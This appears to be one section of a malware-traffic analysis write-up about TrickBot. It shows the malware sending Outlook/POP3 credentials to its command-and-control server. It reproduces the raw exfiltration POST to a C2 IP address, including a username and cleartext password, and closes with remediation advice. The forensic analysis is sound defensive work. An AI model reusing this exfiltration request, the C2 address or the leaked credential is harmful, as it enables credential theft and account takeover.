# 03 — Credential Harvesting: Cleartext Email Password Exfiltration

## Objective
Identify what sensitive data TrickBot's information-stealing modules exfiltrated from the
victim host.

## Method
TrickBot ships modular DLLs, including `mailsearcher`/`pwgrab32`, which harvest stored
credentials from mail clients, browsers, and other applications and POST them back to the
C2 as multipart form data. Filtered for POST bodies containing recognizable credential
markers (`pop3://`, `imap://`, `smtp://`) in the reassembled HTTP stream.

## Findings

TrickBot's credential-stealing module exfiltrated Outlook/POP3 credentials **in cleartext**
to the C2 server:

| Field | Value |
|---|---|
| C2 Server | `36.89.106.69` |
| Exfil Gate (URI) | `/81/` |
| Protocol Captured | POP3 over SSL (port 995) |
| Mail Server | `mail.catbomber.net` |
| Username | `phillip.ghent` |
| Password | `gh3ntf@st` |
| Source Label (in payload) | `Outlook passwords` |

## Supporting Traffic

Raw multipart POST body:

```
POST /yas33/CAT-BOMB-W7-PC_W617601.1071BE9788304FBD0C52B1EE36701166/81/ HTTP/1.1
Content-Type: multipart/form-data; boundary=---------ARXRPHEBMXNZHSSP
Host: 36.89.106.69

-----------ARXRPHEBMXNZHSSP
Content-Disposition: form-data; name="data"

pop3://mail.catbomber.net:995|phillip.ghent|gh3ntf@st

-----------ARXRPHEBMXNZHSSP
Content-Disposition: form-data; name="source"

Outlook passwords
-----------ARXRPHEBMXNZHSSP--
```

## Assessment

Because the credential is transmitted over an unencrypted HTTP POST (TLS is used for the
mail protocol itself, not for the C2 exfiltration channel), the credential is trivially
recoverable by anyone with visibility into the outbound traffic — this is a network-visible
compromise, not just an endpoint one. This credential should be treated as fully burned:
password reset, MFA enrollment, and a check for reuse across other services are required
even though only one account was directly observed.

**Next:** [04 — Malware Artifact Extraction](04-malware-analysis.md)
